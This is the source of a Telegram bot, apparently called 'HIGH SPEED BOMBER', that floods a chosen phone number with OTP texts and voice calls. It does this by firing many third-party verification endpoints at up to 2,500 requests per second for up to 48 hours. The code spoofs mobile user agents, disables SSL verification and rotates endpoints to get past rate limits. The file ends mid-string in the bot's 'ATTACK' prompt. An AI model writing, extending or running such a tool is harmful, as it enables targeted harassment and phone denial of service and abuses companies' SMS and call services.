#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
HIGH SPEED BOMBER  —  main.py  (v9)

Owner   : Sawan (@UR_SAVAN)
Provide : Bhai Sahab Enjoy

Files used (same folder):
  token.txt        bot token
  services.json    endpoints (sms + call)
  providers.py     optional provider pool
  alive.json       auto-saved live endpoints
"""

import asyncio
import json
import os
import random
import re
import sys
import time
import traceback
from pathlib import Path

# ----------------------------------------------------------------------------
# speed-ups (optional)
# ----------------------------------------------------------------------------
import aiohttp
from aiohttp import TCPConnector, ClientTimeout

try:
    import orjson

    def _json_dumps(o):
        return orjson.dumps(o).decode("utf-8")
except Exception:
    def _json_dumps(o):
        return json.dumps(o)

from aiogram import Bot, Dispatcher, F
from aiogram.filters import Command, CommandStart
from aiogram.types import (
    Message, CallbackQuery, InlineKeyboardMarkup, InlineKeyboardButton,
    ReplyKeyboardMarkup, KeyboardButton, BotCommand,
)
from aiogram.exceptions import TelegramBadRequest

BASE = Path(__file__).resolve().parent

OWNER_NAME = "Sawan"
OWNER_HANDLE = "@UR_SAVAN"
OWNER = "Sawan (@UR_SAVAN)"
TAG = "<b>Sawan</b> · @UR_SAVAN"

# ----------------------------------------------------------------------------
# letter style (small caps)
# ----------------------------------------------------------------------------
_SC = {
    "A": "ᴀ", "B": "ʙ", "C": "ᴄ", "D": "ᴅ", "E": "ᴇ", "F": "ꜰ", "G": "ɢ", "H": "ʜ",
    "I": "ɪ", "J": "ᴊ", "K": "ᴋ", "L": "ʟ", "M": "ᴍ", "N": "ɴ", "O": "ᴏ", "P": "ᴘ",
    "Q": "ǫ", "R": "ʀ", "S": "s", "T": "ᴛ", "U": "ᴜ", "V": "ᴠ", "W": "ᴡ", "X": "x",
    "Y": "ʏ", "Z": "ᴢ",
}


def sc(text):
    """Jᴏɪɴ Tʜᴇ Cʜᴀɴɴᴇʟ style: first letter normal cap, rest small caps."""
    if not text:
        return text
    text = str(text)
    out = []
    i, n = 0, len(text)
    word_start = True
    while i < n:
        ch = text[i]
        if ch == "<":
            j = text.find(">", i)
            if j != -1:
                out.append(text[i:j + 1])
                i = j + 1
                continue
        if ch in ("@", "/"):
            j = i + 1
            while j < n and (text[j].isalnum() or text[j] == "_"):
                j += 1
            out.append(text[i:j])
            i = j
            word_start = False
            continue
        if ch.isalpha() and ch.isascii():
            if word_start:
                out.append(ch.upper())
                word_start = False
            else:
                out.append(_SC.get(ch.upper(), ch))
            i += 1
            continue
        out.append(ch)
        word_start = not (ch.isalnum() or ch == "_")
        i += 1
    return "".join(out)


async def say(m, text, **kwargs):
    return await m.answer(sc(text), **kwargs)



# ----------------------------------------------------------------------------
# config
# ----------------------------------------------------------------------------
SPEEDS = [
    ("SLOW", 5),
    ("NORMAL", 15),
    ("FAST", 40),
    ("TURBO", 90),
    ("HIGH", 180),
    ("EXTREME", 350),
    ("MEGA", 600),
    ("INSANE", 1000),
    ("MAX", 2500),
]

DURATIONS = [
    (60, "1m"), (300, "5m"), (900, "15m"), (1800, "30m"),
    (3600, "1h"), (6 * 3600, "6h"), (24 * 3600, "24h"), (48 * 3600, "48h"),
]

UAS = [
    "okhttp/4.9.0",
    "Dalvik/2.1.0 (Linux; U; Android 12)",
    "Mozilla/5.0 (Linux; Android 13; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 11; Redmi Note 9 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0 Mobile Safari/537.36",
]

PHONE_PLACEHOLDERS = (
    "{number}", "{phone}", "{mobile}", "{msisdn}", "{num}",
    "{phone_number}", "{phonenumber}", "{phoneNumber}", "{mobile_number}",
)

FAIL_WORDS = (
    "invalid", "error", "wrong", "failed", "fail", "captcha", "too many",
    "not valid", "already sent", "limit exceeded", "try again", "unsupported",
    "denied", "blocked", "expired", "not found", "unauthorized",
)

OK_WORDS = (
    "otp sent", "otp has been", "otp successfully", "verification code",
    "code sent", "sent successfully", "success", '"success":true',
    '"status":true', '"status":1', '"ok":true', "call_id",
    "call initiated", "will call", "call placed", "call in progress",
    "dialing", "calling", "sms sent",
)


# ----------------------------------------------------------------------------
# helpers
# ----------------------------------------------------------------------------
def fmt_time(sec):
    sec = int(max(0, sec))
    h, rem = divmod(sec, 3600)
    m, s = divmod(rem, 60)
    if h:
        return f"{h:02d}:{m:02d}:{s:02d}"
    return f"{m:02d}:{s:02d}"


def fmt_num(n):
    try:
        return f"{int(n):,}"
    except Exception:
        return str(n)


def _phone_map(num):
    """{target} {phone} {local} {intl} {cc} {ua} ... sab yahan se bharte hain."""
    digits = re.sub(r"\D", "", str(num or ""))
    if len(digits) > 10:
        cc, local = digits[:-10], digits[-10:]
    else:
        cc, local = "91", digits
    return {
        "target": digits,
        "number": digits,
        "num": digits,
        "msisdn": digits,
        "phone": local,
        "mobile": local,
        "phone_number": local,
        "phonenumber": local,
        "phoneNumber": local,
        "mobile_number": local,
        "mobno": local,
        "p": local,
        "bare": local,
        "local": local,
        "intl": ("+" + digits) if len(digits) > 10 else ("+91" + digits),
        "cc": cc,
        "ua": random.choice(UAS),
    }


def _sub_num(val, num):
    """Recursive placeholder fill (nested dict/list bhi)."""
    if num is None:
        return val
    mp = num if isinstance(num, dict) else _phone_map(num)
    if isinstance(val, str):
        if "{" not in val:
            return val
        s = val
        s = s.replace("{cc}{target}", mp["target"]).replace("{cc}{phone}", mp["target"])
        for k, v in mp.items():
            ph = "{" + k + "}"
            if ph in s:
                s = s.replace(ph, str(v))
        return s
    if isinstance(val, dict):
        return {k: _sub_num(v, mp) for k, v in val.items()}
    if isinstance(val, list):
        return [_sub_num(v, mp) for v in val]
    return val


def _load_token():
    t = os.getenv("BOT_TOKEN", "").strip()
    if t:
        return t
    for name in ("token.txt", "TOKEN.txt", "token"):
        p = BASE / name
        if p.exists():
            try:
                t = p.read_text(encoding="utf-8", errors="ignore").strip()
            except Exception:
                t = ""
            if t:
                return t
    return ""


# ----------------------------------------------------------------------------
# services.json loader (handles several shapes)
# ----------------------------------------------------------------------------
def _extract_list(raw):
    sms, call = [], []
    if isinstance(raw, list):
        for e in raw:
            if isinstance(e, str):
                if e.strip():
                    sms.append(e.strip())
                continue
            if not isinstance(e, dict):
                continue
            kind = str(e.get("type") or e.get("kind") or e.get("mode") or "").lower()
            if "call" in kind or "voice" in kind:
                call.append(e)
            else:
                sms.append(e)
        return sms, call

    if isinstance(raw, dict):
        for k, v in raw.items():
            kl = str(k).lower()
            if isinstance(v, list):
                if "call" in kl or "voice" in kl:
                    call.extend(v)
                elif "sms" in kl or "otp" in kl:
                    sms.extend(v)
                elif kl in ("endpoints", "services", "data", "list", "all", "apis"):
                    s2, c2 = _extract_list(v)
                    sms += s2
                    call += c2
            elif isinstance(v, dict):
                if "call" in kl or "voice" in kl:
                    s2, c2 = _extract_list(v)
                    call += c2 or s2
                elif "sms" in kl or "otp" in kl:
                    s2, c2 = _extract_list(v)
                    sms += s2 or c2
                elif kl in ("endpoints", "services", "data", "list", "all", "apis"):
                    s2, c2 = _extract_list(v)
                    sms += s2
                    call += c2
        return sms, call

    return sms, call


def _payload_of(e):
    """Return (payload, encoding)."""
    enc_map = {
        "payload": "json", "json": "json", "body": "json", "data": "json",
        "form": "form", "params": "params", "query": "params", "post": "json",
    }
    for key in ("payload", "json", "body", "data", "form", "params", "query", "post"):
        if key in e and e[key]:
            v = e[key]
            if isinstance(v, str):
                try:
                    v = json.loads(v)
                except Exception:
                    continue
            if isinstance(v, (dict, list)) and v:
                return v, enc_map.get(key, "json")
    return {}, "json"


def _norm_ep(e, kind):
    if isinstance(e, str):
        return {
            "url": e.strip(), "method": "GET", "payload": {}, "enc": "json",
            "headers": {}, "success": "", "kind": kind, "name": "",
        }
    if not isinstance(e, dict):
        return None

    url = e.get("url") or e.get("endpoint") or e.get("link") or e.get("api") or ""
    if not url:
        return None

    payload, enc = _payload_of(e)
    method = str(e.get("method") or ("POST" if payload else "GET")).upper()

    headers = e.get("headers") or e.get("header") or {}
    if isinstance(headers, str):
        try:
            headers = json.loads(headers)
        except Exception:
            headers = {}
    if not isinstance(headers, dict):
        headers = {}
    headers = {str(k): str(v) for k, v in headers.items()}

    success = e.get("success") or e.get("success_key") or e.get("success_text") or e.get("success_msg") or ""
    name = e.get("name") or e.get("service") or e.get("app") or e.get("site") or ""

    cookies = e.get("cookies") or {}
    if isinstance(cookies, str):
        try:
            cookies = json.loads(cookies)
        except Exception:
            cookies = {}
    if not isinstance(cookies, dict):
        cookies = {}

    return {
        "url": str(url).strip(),
        "method": method,
        "payload": payload,
        "enc": enc,
        "headers": headers,
        "cookies": {str(k): str(v) for k, v in cookies.items()},
        "success": str(success).lower().strip(),
        "kind": kind,
        "name": str(name)[:40],
    }


def load_services():
    sms_raw, call_raw = [], []
    path = None
    for name in ("services.json", "services.js", "services.txt"):
        p = BASE / name
        if p.exists():
            path = p
            break

    if path:
        try:
            raw = json.loads(path.read_text(encoding="utf-8", errors="ignore"))
            s, c = _extract_list(raw)
            sms_raw += s
            call_raw += c
        except Exception as ex:
            print("services.json load error:", ex)

    # fallback: purani endpoints.json (plain list)
    if not sms_raw and not call_raw:
        for name in ("endpoints.json", "endpoints.js"):
            p2 = BASE / name
            if p2.exists():
                try:
                    raw = json.loads(p2.read_text(encoding="utf-8", errors="ignore"))
                    s, c = _extract_list(raw)
                    sms_raw += s
                    call_raw += c
                except Exception as ex:
                    print("endpoints.json load error:", ex)
                break

    sms, call = [], []
    seen = set()
    for e in sms_raw:
        ep = _norm_ep(e, "sms")
        if ep and ep["url"] not in seen:
            seen.add(ep["url"])
            sms.append(ep)
    seen = set()
    for e in call_raw:
        ep = _norm_ep(e, "call")
        if ep and ep["url"] not in seen:
            seen.add(ep["url"])
            call.append(ep)

    return sms, call


# ----------------------------------------------------------------------------
# providers.py loader (optional)
# ----------------------------------------------------------------------------
def load_providers():
    path = BASE / "providers.py"
    if not path.exists():
        return []
    try:
        import importlib.util
        spec = importlib.util.spec_from_file_location("providers_local", str(path))
        mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(mod)
    except Exception as ex:
        print("providers.py load error:", ex)
        return []

    data = None
    for attr in ("PROVIDERS", "providers", "PROVIDER_LIST", "DATA", "LIST", "ALL"):
        v = getattr(mod, attr, None)
        if isinstance(v, (list, dict)):
            data = v
            break
    if data is None:
        try:
            v = mod.get_providers()
            if isinstance(v, (list, dict)):
                data = v
        except Exception:
            pass

    if isinstance(data, dict):
        data = [dict(v, name=k) for k, v in data.items() if isinstance(v, dict)]
    return data if isinstance(data, list) else []


def _sub_any(val, mapping):
    if isinstance(val, str):
        for k, v in mapping.items():
            if "{" + k + "}" in val:
                val = val.replace("{" + k + "}", str(v))
        return val
    if isinstance(val, dict):
        return {k: _sub_any(v, mapping) for k, v in val.items()}
    if isinstance(val, list):
        return [_sub_any(v, mapping) for v in val]
    return val


def provider_endpoints(providers):
    eps = []
    for p in providers:
        if not isinstance(p, dict):
            continue
        if p.get("enabled") is False:
            continue

        keys = p.get("keys") or p.get("key") or p.get("api_keys") or p.get("api_key") or []
        if isinstance(keys, str):
            keys = [keys]
        if not keys:
            continue

        url = p.get("url") or p.get("endpoint") or ""
        if not url:
            continue

        payload, enc = _payload_of(p)
        if not payload:
            continue

        method = str(p.get("method") or "POST").upper()
        headers = p.get("headers") or {}
        if not isinstance(headers, dict):
            headers = {}

        sender = p.get("sender") or p.get("sender_id") or p.get("from") or ""
        template = p.get("template") or p.get("template_id") or p.get("dlt_template") or ""
        message = p.get("message") or "Your OTP code is {code}. Do not share it with anyone."

        for k in keys:
            k = str(k)
            mp = {
                "key": k, "api_key": k, "apikey": k, "auth": k, "token": k,
                "sender": sender, "sender_id": sender, "template": template,
                "template_id": template, "message": message, "code": "123456",
            }
            eps.append({
                "url": str(url),
                "method": method,
                "payload": _sub_any(payload, mp),
                "enc": enc,
                "headers": {str(hk): str(_sub_any(hv, mp)) for hk, hv in headers.items()},
                "success": str(p.get("success") or "").lower().strip(),
                "kind": "sms",
                "name": str(p.get("name") or "provider")[:40],
            })
    return eps


# ----------------------------------------------------------------------------
# Engine
# ----------------------------------------------------------------------------
class Engine:
    def __init__(self, sms_eps, call_eps, providers):
        self.sms_eps = list(sms_eps)
        self.call_eps = list(call_eps)
        self.prov_eps = provider_endpoints(providers)
        self.providers = providers
        if self.prov_eps:
            self.sms_eps = self.sms_eps + self.prov_eps

        self.alive = self._load_alive()

        self.pool = []
        self.ep_until = {}
        self.ep_dead = {}
        self._idx = 0

        self.session = None
        self.running = False
        self.job = None
        self.pending = set()

        self.target = ""
        self.mode = "sms"
        self.speed_name = "EXTREME"
        self.rps = 350
        self.duration = 120
        self.start_ts = 0.0
        self.end_ts = 0.0
        self.cooldown = 0.5
        self.max_conc = 240
        self.ep_fail = {}
        self.stats = self._blank_stats()
        self.rate = 0.0
        self._last_sent = 0
        self._last_ts = 0.0
        self.service_on = True

    @staticmethod
    def _blank_stats():
        return {"sent": 0, "hit": 0, "err": 0, "s2": 0, "s4": 0, "s5": 0}

    def _load_alive(self):
        p = BASE / "alive.json"
        if not p.exists():
            return set()
        try:
            raw = json.loads(p.read_text(encoding="utf-8", errors="ignore"))
            if isinstance(raw, dict):
                raw = raw.get("alive", [])
            if isinstance(raw, list):
                out = set()
                for x in raw:
                    s = str(x)
                    if "127.0.0.1" in s or "localhost" in s:
                        continue
                    out.add(s)
                return out
        except Exception:
            pass
        return set()

    async def ensure_session(self):
        if self.session is None or self.session.closed:
            lim = max(40, min(340, int(self.max_conc) + 20))
            conn = TCPConnector(
                limit=lim,
                limit_per_host=6,
                ttl_dns_cache=300,
                ssl=False,
                force_close=True,
                enable_cleanup_closed=False,
            )
            self.session = aiohttp.ClientSession(
                connector=conn,
                timeout=ClientTimeout(total=5, connect=2.5, sock_read=3.5),
                json_serialize=_json_dumps,
            )

    def _save_alive(self):
        try:
            (BASE / "alive.json").write_text(
                json.dumps({"alive": sorted(self.alive), "ts": int(time.time())}),
                encoding="utf-8",
            )
        except Exception:
            pass

    def _build_pool(self, mode):
        if mode == "sms":
            pool = list(self.sms_eps)
        elif mode == "call":
            pool = list(self.call_eps)
        else:
            pool = []
            a, b = self.sms_eps, self.call_eps
            for i in range(max(len(a), len(b))):
                if i < len(a):
                    pool.append(a[i])
                if i < len(b):
                    pool.append(b[i])

        if self.alive:
            pool.sort(key=lambda e: 0 if e["url"] in self.alive else 1)
        return pool

    def _prepare(self, pool, num):
        out = []
        mp = _phone_map(num)
        for i, ep in enumerate(pool):
            e2 = dict(ep)
            e2["id"] = i
            e2["url_final"] = _sub_num(ep["url"], mp)

            pay = ep.get("payload") or {}
            if pay:
                p2 = _sub_num(pay, mp)
                enc = ep.get("enc", "json")
                if enc == "params":
                    e2["params_final"] = p2
                elif enc == "form":
                    e2["form_final"] = p2
                else:
                    e2["json_final"] = p2

            h = {}
            for k, v in (ep.get("headers") or {}).items():
                lk = str(k).lower()
                if lk in ("content-length", "host", "connection"):
                    continue
                h[str(k)] = str(_sub_num(v, mp))
            if not any(k.lower() == "user-agent" for k in h):
                h["User-Agent"] = random.choice(UAS)
            if not any(k.lower() == "accept" for k in h):
                h["Accept"] = "*/*"
            e2["headers_final"] = h

            ck = ep.get("cookies") or {}
            if isinstance(ck, dict) and ck:
                e2["cookies_final"] = {str(k): str(_sub_num(v, mp)) for k, v in ck.items()}
            out.append(e2)
        return out

    @staticmethod
    def _is_hit(ep, body):
        tok = ep.get("success") or ""
        if tok:
            return tok in body
        if any(w in body for w in FAIL_WORDS):
            return False
        return any(w in body for w in OK_WORDS)

    async def start(self, target, mode, rps, duration, speed_name):
        if self.running:
            return False, "already running — STOP first"

        pool = self._build_pool(mode)
        if not pool:
            return False, f"no {mode.upper()} endpoints (check services.json)"

        await self.ensure_session()

        self.pool = self._prepare(pool, target)
        self.ep_until = {}
        self.ep_dead = {}
        self._idx = 0
        self.target = target
        self.mode = mode
        self.rps = max(1, int(rps))
        self.speed_name = speed_name
        self.duration = int(duration)
        self.start_ts = time.time()
        self.end_ts = self.start_ts + self.duration
        self.cooldown = max(0.05, len(self.pool) / max(1.0, self.rps) * 0.9)
        self.stats = self._blank_stats()
        self._last_sent = 0
        self._last_ts = time.monotonic()
        self.rate = 0.0
        self.max_conc = max(30, min(320, int(self.rps * 0.8) + 10))
        self.ep_fail = {}
        self.pending = set()
        self.running = True
        self.job = asyncio.create_task(self._dispatcher())
        return True, ""

    def set_speed(self, name, rps):
        self.speed_name = name
        self.rps = max(1, int(rps))
        if self.pool:
            self.cooldown = max(0.05, len(self.pool) / max(1.0, self.rps) * 0.9)
        self.max_conc = max(30, min(320, int(self.rps * 0.8) + 10))

    async def stop(self):
        if not self.running:
            return False
        self.running = False
        if self.job:
            self.job.cancel()
            self.job = None
        for t in list(self.pending):
            t.cancel()
        self.pending.clear()
        return True

    def _pick(self, pool, n):
        now = time.monotonic()
        until = self.ep_until
        idx = self._idx
        limit = min(n, 64)
        for _ in range(limit):
            idx = (idx + 1) % n
            ep = pool[idx]
            if until.get(ep["id"], 0.0) <= now:
                self._idx = idx
                return ep
        self._idx = idx
        return None

    async def _dispatcher(self):
        pool = self.pool
        n = len(pool)
        interval = 1.0 / max(1, self.rps)
        next_t = time.monotonic()

        while self.running:
            if time.time() >= self.end_ts:
                break

            mono = time.monotonic()
            if next_t > mono:
                await asyncio.sleep(min(next_t - mono, 0.2))
                continue

            if len(self.pending) >= self.max_conc:
                await asyncio.sleep(0.01)
                continue

            ep = self._pick(pool, n)
            if ep is None:
                await asyncio.sleep(0.01)
                continue

            t = asyncio.create_task(self._fire(ep))
            self.pending.add(t)
            t.add_done_callback(self.pending.discard)
            next_t += interval
            if next_t < mono:
                next_t = mono

        self.running = False
        try:
            await asyncio.gather(*list(self.pending), return_exceptions=True)
        except Exception:
            pass
        self.pending.clear()

    def _penalize(self, ep, secs):
        """Dead-ish endpoint ko thoda long cooldown, baar baar fail ho to bahar."""
        eid = ep["id"]
        c = self.ep_fail.get(eid, 0) + 1
        self.ep_fail[eid] = c
        if c >= 4:
            secs = max(secs, 600)
        now = time.monotonic()
        self.ep_until[eid] = now + secs
        self.ep_dead[eid] = now + secs

    async def _fire(self, ep):
        st = self.stats
        st["sent"] += 1
        try:
            kwargs = {"headers": ep["headers_final"]}
            if "json_final" in ep:
                kwargs["json"] = ep["json_final"]
            if "form_final" in ep:
                kwargs["data"] = ep["form_final"]
            if "params_final" in ep:
                kwargs["params"] = ep["params_final"]
            if "cookies_final" in ep:
                kwargs["cookies"] = ep["cookies_final"]

            async with self.session.request(ep["method"], ep["url_final"], **kwargs) as r:
                status = r.status
                body = (await r.content.read(3000)).decode("utf-8", "ignore").lower()
                now = time.monotonic()

                if 200 <= status < 300:
                    st["s2"] += 1
                elif 400 <= status < 500:
                    st["s4"] += 1
                else:
                    st["s5"] += 1

                if status < 400 and self._is_hit(ep, body):
                    st["hit"] += 1
                    self.ep_fail.pop(ep["id"], None)
                    if ep["url"] not in self.alive:
                        self.alive.add(ep["url"])
                    self.ep_until[ep["id"]] = now + self.cooldown
                    self.ep_dead.pop(ep["id"], None)
                elif status in (403, 404, 405, 410):
                    self._penalize(ep, 45)
                elif status == 429:
                    self.ep_until[ep["id"]] = now + 12
                    self.ep_dead[ep["id"]] = now + 12
                else:
                    self.ep_until[ep["id"]] = now + self.cooldown
                    self.ep_dead.pop(ep["id"], None)
        except asyncio.CancelledError:
            raise
        except Exception:
            st["err"] += 1
            self._penalize(ep, 60)

    def sample_rate(self):
        now = time.monotonic()
        dt = now - self._last_ts
        if dt >= 0.5:
            sent = self.stats["sent"]
            self.rate = (sent - self._last_sent) / dt
            self._last_sent = sent
            self._last_ts = now
        return self.rate

    def alive_count(self):
        now = time.monotonic()
        dead = self.ep_dead
        return sum(1 for ep in self.pool if dead.get(ep["id"], 0.0) <= now)

    # --- diag ---------------------------------------------------------------
    async def diag(self, target, concurrency=200):
        await self.ensure_session()
        eps = self._prepare(list(self.sms_eps) + list(self.call_eps), target)
        sem = asyncio.Semaphore(concurrency)
        alive = set()
        ok_count = 0
        total = len(eps)

        async def test(ep):
            async with sem:
                try:
                    kwargs = {"headers": ep["headers_final"]}
                    if "json_final" in ep:
                        kwargs["json"] = ep["json_final"]
                    if "form_final" in ep:
                        kwargs["data"] = ep["form_final"]
                    if "params_final" in ep:
                        kwargs["params"] = ep["params_final"]
                    async with self.session.request(ep["method"], ep["url_final"], **kwargs) as r:
                        body = (await r.content.read(3000)).decode("utf-8", "ignore").lower()
                        if r.status < 400 and self._is_hit(ep, body):
                            return ep["url"], True
                        return ep["url"], False
                except Exception:
                    return ep["url"], False

        results = await asyncio.gather(*[test(ep) for ep in eps])
        for url, ok in results:
            if ok:
                alive.add(url)
                ok_count += 1

        if alive:
            self.alive |= alive
            self._save_alive()

        return {"total": total, "alive": ok_count, "alive_urls": sorted(alive)}


# ----------------------------------------------------------------------------
# UI texts
# ----------------------------------------------------------------------------
def menu_text():
    e = engine
    status = "🟢 idle" if not e.running else "🔴 running"
    return sc(
        f"👑 {TAG}\n"
        "⚡ <b>HIGH SPEED BOMBER</b>\n\n"
        f"📡 sms <b>{fmt_num(len(e.sms_eps))}</b> · 📞 call <b>{fmt_num(len(e.call_eps))}</b>\n"
        f"🎚 {e.speed_name} · {e.rps}/s\n"
        f"{status}\n\n"
        "pick one 👇"
    )


def live_text():
    e = engine
    now = time.time()
    elapsed = now - e.start_ts
    remain = max(0, e.end_ts - now)
    st = e.stats
    pool = len(e.pool)
    alive = e.alive_count()
    mode_label = {"sms": "SMS", "call": "CALL", "mix": "MIX"}.get(e.mode, "SMS")
    icon = "🟢" if e.running else "🔴"
    bar_len = 12
    done = 0 if e.duration <= 0 else min(bar_len, int(bar_len * elapsed / e.duration))
    bar = "▰" * done + "▱" * (bar_len - done)

    return sc(
        f"{icon} <b>{mode_label} BOMBER</b>\n"
        f"📱 <b>{e.target}</b>\n"
        f"🎚 {e.speed_name} · {e.rps}/s\n"
        f"⏱ {fmt_time(elapsed)} / {fmt_time(e.duration)} · {fmt_time(remain)} left\n"
        f"{bar}\n\n"
        f"sent <b>{fmt_num(st['sent'])}</b> · hit <b>{fmt_num(st['hit'])}</b>\n"
        f"alive <b>{alive}/{pool}</b> · rate <b>{e.rate:.0f}/s</b>\n"
        f"2xx {fmt_num(st['s2'])} · 4xx {fmt_num(st['s4'])} · err {fmt_num(st['err'])}\n"
        f"workers <b>{fmt_num(e.max_conc)}</b>"
    )


def summary_text():
    e = engine
    st = e.stats
    elapsed = max(1.0, time.time() - e.start_ts)
    avg = st["sent"] / elapsed
    mode_label = {"sms": "SMS", "call": "CALL", "mix": "MIX"}.get(e.mode, "SMS")
    return sc(
        f"✅ <b>stopped · {mode_label}</b>\n"
        f"📱 <b>{e.target}</b>\n"
        f"⏱ {fmt_time(elapsed)} · {e.speed_name} {e.rps}/s\n\n"
        f"sent <b>{fmt_num(st['sent'])}</b> · hit <b>{fmt_num(st['hit'])}</b>\n"
        f"avg <b>{avg:.0f}/s</b>\n"
        f"2xx {fmt_num(st['s2'])} · 4xx {fmt_num(st['s4'])} · err {fmt_num(st['err'])}"
    )


def guide_text():
    return sc(
        "⚡ <b>how to</b>\n\n"
        "1 · SMS / CALL / MIX dabao\n"
        "2 · number bhejo (country code)\n"
        "3 · time chuno\n"
        "4 · live panel khud chalta hai\n"
        "5 · 🛑 STOP — kabhi bhi\n\n"
        "/speed  /stats  /stop  /diag  /providers"
    )


def providers_text():
    e = engine
    lines = ["🔌 <b>providers</b>", ""]
    if not e.providers:
        lines.append("providers.py missing ya khali.")
    else:
        for p in e.providers[:30]:
            if not isinstance(p, dict):
                continue
            name = p.get("name") or p.get("id") or "?"
            enabled = p.get("enabled", True)
            keys = p.get("keys") or p.get("key") or []
            if isinstance(keys, str):
                keys = [keys]
            lines.append(f"{'🟢' if enabled else '🔴'} <b>{name}</b> · {len(keys)} keys")
    lines.append("")
    lines.append(f"endpoints <b>{fmt_num(len(e.prov_eps))}</b>")
    return sc("\n".join(lines))


# ----------------------------------------------------------------------------
# Keyboards
# ----------------------------------------------------------------------------
def main_reply_kb():
    kb = [
        [KeyboardButton(text=sc("⚡ SMS")), KeyboardButton(text=sc("📞 CALL"))],
        [KeyboardButton(text=sc("🔥 MIX")), KeyboardButton(text=sc("🎚 speed"))],
        [KeyboardButton(text=sc("📊 stats")), KeyboardButton(text=sc("🧪 test api"))],
        [KeyboardButton(text=sc("📖 guide")), KeyboardButton(text=sc("🛑 stop"))],
    ]
    return ReplyKeyboardMarkup(keyboard=kb, resize_keyboard=True)


def main_inline_kb():
    return InlineKeyboardMarkup(inline_keyboard=[
        [
            InlineKeyboardButton(text=sc("⚡ SMS"), callback_data="mode:sms"),
            InlineKeyboardButton(text=sc("📞 CALL"), callback_data="mode:call"),
            InlineKeyboardButton(text=sc("🔥 MIX"), callback_data="mode:mix"),
        ],
        [
            InlineKeyboardButton(text=sc("🎚 speed"), callback_data="speed_menu"),
            InlineKeyboardButton(text=sc("📊 stats"), callback_data="stats"),
        ],
    ])


def speed_kb():
    rows = []
    row = []
    for name, rps in SPEEDS:
        row.append(InlineKeyboardButton(text=sc(f"{name} · {rps}/s"), callback_data=f"spd:{name}:{rps}"))
        if len(row) == 2:
            rows.append(row)
            row = []
    if row:
        rows.append(row)
    rows.append([InlineKeyboardButton(text=sc("← back"), callback_data="menu")])
    return InlineKeyboardMarkup(inline_keyboard=rows)


def dur_kb(mode):
    rows = []
    row = []
    for sec, label in DURATIONS:
        row.append(InlineKeyboardButton(text=sc(label), callback_data=f"go:{mode}:{sec}"))
        if len(row) == 4:
            rows.append(row)
            row = []
    if row:
        rows.append(row)
    rows.append([InlineKeyboardButton(text=sc("✕ cancel"), callback_data="menu")])
    return InlineKeyboardMarkup(inline_keyboard=rows)


def live_kb():
    return InlineKeyboardMarkup(inline_keyboard=[[
        InlineKeyboardButton(text=sc("🛑 stop"), callback_data="stop"),
        InlineKeyboardButton(text=sc("🎚 speed"), callback_data="speed_menu"),
        InlineKeyboardButton(text=sc("↻ refresh"), callback_data="refresh"),
    ]])


# ----------------------------------------------------------------------------
# Bot
# ----------------------------------------------------------------------------
def make_bot(token):
    try:
        from aiogram.client.default import DefaultBotProperties
        return Bot(token, default=DefaultBotProperties(parse_mode="HTML"))
    except Exception:
        return Bot(token, parse_mode="HTML")


dp = Dispatcher()
user_state = {}
engine = None


async def safe_edit(cb: CallbackQuery, text, kb=None):
    if not isinstance(cb.message, Message):
        return
    try:
        await cb.message.edit_text(sc(text), reply_markup=kb)
    except TelegramBadRequest:
        pass
    except Exception:
        pass


async def live_updater(bot, chat_id, message_id):
    last_text = ""
    while True:
        await asyncio.sleep(1.5)
        engine.sample_rate()
        txt = live_text()
        if txt != last_text:
            try:
                await bot.edit_message_text(
                    text=txt, chat_id=chat_id, message_id=message_id,
                    reply_markup=live_kb() if engine.running else None,
                )
                last_text = txt
            except TelegramBadRequest:
                pass
            except Exception:
                break
        if not engine.running:
            break

    try:
        await bot.edit_message_text(
            text=summary_text(), chat_id=chat_id, message_id=message_id, reply_markup=None,
        )
    except Exception:
        try:
            await bot.send_message(chat_id, sc(summary_text()))
        except Exception:
            pass


# --- commands ---------------------------------------------------------------
@dp.message(CommandStart())
async def cmd_start(m: Message):
    user_state.pop(m.from_user.id, None)
    await say(m, 
        f"👑 {TAG}\n"
        "⚡ <b>HIGH SPEED BOMBER</b>\n\n"
        "buttons 👇",
        reply_markup=main_reply_kb(),
    )
    await say(m, 
        "⚡ <b>quick panel</b>",
        reply_markup=main_inline_kb(),
    )


@dp.message(Command("help", "guide"))
async def cmd_help(m: Message):
    await say(m, guide_text(), reply_markup=main_reply_kb())


@dp.message(Command("speed"))
async def cmd_speed(m: Message):
    await say(m, 
        f"🎚 <b>speed</b>\nnow <b>{engine.speed_name} · {engine.rps}/s</b>\n\npick 👇",
        reply_markup=speed_kb(),
    )


@dp.message(Command("stats"))
async def cmd_stats(m: Message):
    if engine.running:
        engine.sample_rate()
        await say(m, live_text(), reply_markup=live_kb())
    else:
        await say(m, 
            "📊 <b>stats</b>\n\nidle\n"
            f"🎚 {engine.speed_name} · {engine.rps}/s\n"
            f"📡 {len(engine.sms_eps)} · 📞 {len(engine.call_eps)}",
            reply_markup=main_inline_kb(),
        )


@dp.message(Command("stop"))
async def cmd_stop(m: Message):
    if await engine.stop():
        await say(m, "🛑 stopped")
    else:
        await say(m, "no job running.")


@dp.message(Command("providers"))
async def cmd_providers(m: Message):
    await say(m, providers_text(), reply_markup=main_reply_kb())


@dp.message(Command("diag"))
async def cmd_diag(m: Message):
    if engine.running:
        await say(m, "job running — STOP first, then /diag")
        return
    parts = (m.text or "").split(maxsplit=1)
    target = re.sub(r"[^\d]", "", parts[1]) if len(parts) > 1 else (engine.target or "9999999999")
    if not (7 <= len(target) <= 15):
        target = "9999999999"

    wait_msg = await say(m, 
        f"🧪 <b>test api</b>\n"
        f"{len(engine.sms_eps) + len(engine.call_eps)} endpoints · <code>{target}</code>\n\n"
        "⏳ testing... 15–40s"
    )
    try:
        res = await engine.diag(target)
        await wait_msg.edit_text(sc(
            "🧪 <b>done</b>\n\n"
            f"live <b>{res['alive']}</b> / {res['total']}\n\n"
            "saved → alive.json"
        ))
    except Exception as ex:
        await wait_msg.edit_text(sc(f"❌ diag error: <code>{str(ex)[:120]}</code>"))


# --- reply buttons ----------------------------------------------------------
async def ask_number(m: Message, mode: str):
    user_state[m.from_user.id] = {"step": "number", "mode": mode}
    label = {"sms": "SMS", "call": "CALL", "mix": "MIX"}[mode]
    await say(m, 
        f"⚡ <b>{label} ATTACK</b>\n\n"
        "📱 number bhejo (country code)\n"
